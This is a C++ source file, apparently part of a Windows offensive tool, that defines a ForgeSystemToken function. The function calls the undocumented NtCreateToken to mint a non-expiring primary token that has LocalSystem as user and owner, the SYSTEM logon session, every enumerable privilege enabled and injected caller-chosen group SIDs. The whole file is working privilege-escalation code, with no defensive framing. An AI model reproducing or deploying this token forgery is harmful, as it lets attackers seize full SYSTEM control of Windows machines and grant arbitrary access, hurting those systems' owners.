#include "pch.h"
#include "token_forge.h"
#include "nt_defs.h"
#include "token_utils.h"
#include <vector>
#include <iostream>

#define MAX_PRIV_COUNT 45

HANDLE ForgeSystemToken(HANDLE hSourceToken, const std::vector<PSID>& sidsToInject) {
    HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");
    if (!hNtdll) {
        return NULL;
    }
    auto NtCreateToken = (PNT_CREATE_TOKEN)GetProcAddress(hNtdll, "NtCreateToken");

    if (!NtCreateToken) {
        return NULL;
    }

    std::vector<BYTE> bufStats, bufSource, bufUser, bufGroups, bufPrivs, bufOwner, bufPrimary, bufDacl;

    if (!GetTokenInfo(hSourceToken, TokenStatistics, bufStats) ||
        !GetTokenInfo(hSourceToken, TokenSource, bufSource) ||
        !GetTokenInfo(hSourceToken, TokenUser, bufUser) ||
        !GetTokenInfo(hSourceToken, TokenGroups, bufGroups) ||
        !GetTokenInfo(hSourceToken, TokenPrivileges, bufPrivs) ||
        !GetTokenInfo(hSourceToken, TokenOwner, bufOwner) ||
        !GetTokenInfo(hSourceToken, TokenPrimaryGroup, bufPrimary) ||
        !GetTokenInfo(hSourceToken, TokenDefaultDacl, bufDacl)) {
        return NULL;
    }

    PTOKEN_GROUPS pOriginalGroups = (PTOKEN_GROUPS)bufGroups.data();
    PTOKEN_DEFAULT_DACL pDefaultDacl = (PTOKEN_DEFAULT_DACL)bufDacl.data();
    PTOKEN_SOURCE pSource = (PTOKEN_SOURCE)bufSource.data();

    DWORD newGroupCount = pOriginalGroups->GroupCount + (DWORD)sidsToInject.size();

    std::vector<BYTE> newGroupsBuffer(
        sizeof(TOKEN_GROUPS) + (newGroupCount * sizeof(SID_AND_ATTRIBUTES)) + 0x1000);
    PTOKEN_GROUPS pNewGroups = (PTOKEN_GROUPS)newGroupsBuffer.data();
    pNewGroups->GroupCount = newGroupCount;

    for (DWORD i = 0; i < pOriginalGroups->GroupCount; i++) {
        pNewGroups->Groups[i].Sid = pOriginalGroups->Groups[i].Sid;
        pNewGroups->Groups[i].Attributes = pOriginalGroups->Groups[i].Attributes;
    }

    DWORD const ATTR_INJECT = SE_GROUP_ENABLED | SE_GROUP_ENABLED_BY_DEFAULT | SE_GROUP_OWNER;

    for (size_t i = 0; i < sidsToInject.size(); i++) {
        DWORD currentIndex = pOriginalGroups->GroupCount + (DWORD)i;
        pNewGroups->Groups[currentIndex].Sid = sidsToInject[i];
        pNewGroups->Groups[currentIndex].Attributes = ATTR_INJECT;
    }

    SECURITY_QUALITY_OF_SERVICE sqos = {
            sizeof(sqos),
            SecurityImpersonation,
            SECURITY_DYNAMIC_TRACKING,
            FALSE };
    OBJECT_ATTRIBUTES oa = {
            sizeof(oa),
            0,
            0,
            0,
            0,
            &sqos };

    HANDLE hNewToken = NULL;
    LUID authId = SYSTEM_LUID;
    LARGE_INTEGER expTime = { 0xFFFFFFFF, 0x7FFFFFFF }; // Infinite

    std::vector<BYTE> fullPrivsBuffer(
        sizeof(TOKEN_PRIVILEGES) + (MAX_PRIV_COUNT * sizeof(LUID_AND_ATTRIBUTES)));
    PTOKEN_PRIVILEGES pFullPrivs = (PTOKEN_PRIVILEGES)fullPrivsBuffer.data();

    DWORD privCount = 0;
    for (DWORD i = 2; i < MAX_PRIV_COUNT + 2; i++) {
        LUID luid = { i, 0 };
        wchar_t name[256];
        DWORD nameLen = 256;
        if (LookupPrivilegeNameW(NULL, &luid, name, &nameLen)) {
            pFullPrivs->Privileges[privCount].Luid = luid;
            pFullPrivs->Privileges[privCount].Attributes = SE_PRIVILEGE_ENABLED | SE_PRIVILEGE_ENABLED_BY_DEFAULT;
            privCount++;
        }
    }
    pFullPrivs->PrivilegeCount = privCount;

    PSID pSystemSid = NULL;
    SID_IDENTIFIER_AUTHORITY ntAuthority = SECURITY_NT_AUTHORITY;
    AllocateAndInitializeSid(
        &ntAuthority,
        1,
        SECURITY_LOCAL_SYSTEM_RID,
        0, 0, 0, 0, 0, 0, 0,
        &pSystemSid);

    TOKEN_USER systemUser = { 0 };
    systemUser.User.Sid = pSystemSid;
    systemUser.User.Attributes = 0;

    TOKEN_OWNER tokenOwner = { pSystemSid };
    TOKEN_PRIMARY_GROUP tokenPrimaryGroup = { pSystemSid };

    NTSTATUS status = NtCreateToken(
        &hNewToken,
        TOKEN_ALL_ACCESS,
        &oa,
        TokenPrimary,
        &authId,      // SYSTEM_LUID
        &expTime,
        &systemUser,  // User
        pNewGroups,   // Groups
        pFullPrivs,   // Privileges
        &tokenOwner,  // Owner
        &tokenPrimaryGroup, // PrimaryGroup
        pDefaultDacl, // DACL
        pSource
    );

    if (pSystemSid) {
        FreeSid(pSystemSid);
    }

    if (status == 0 && hNewToken != NULL) {
        return hNewToken;
    }
    else {
        if (hNewToken != NULL) {
            CloseHandle(hNewToken);
        }
        return NULL;
    }
}
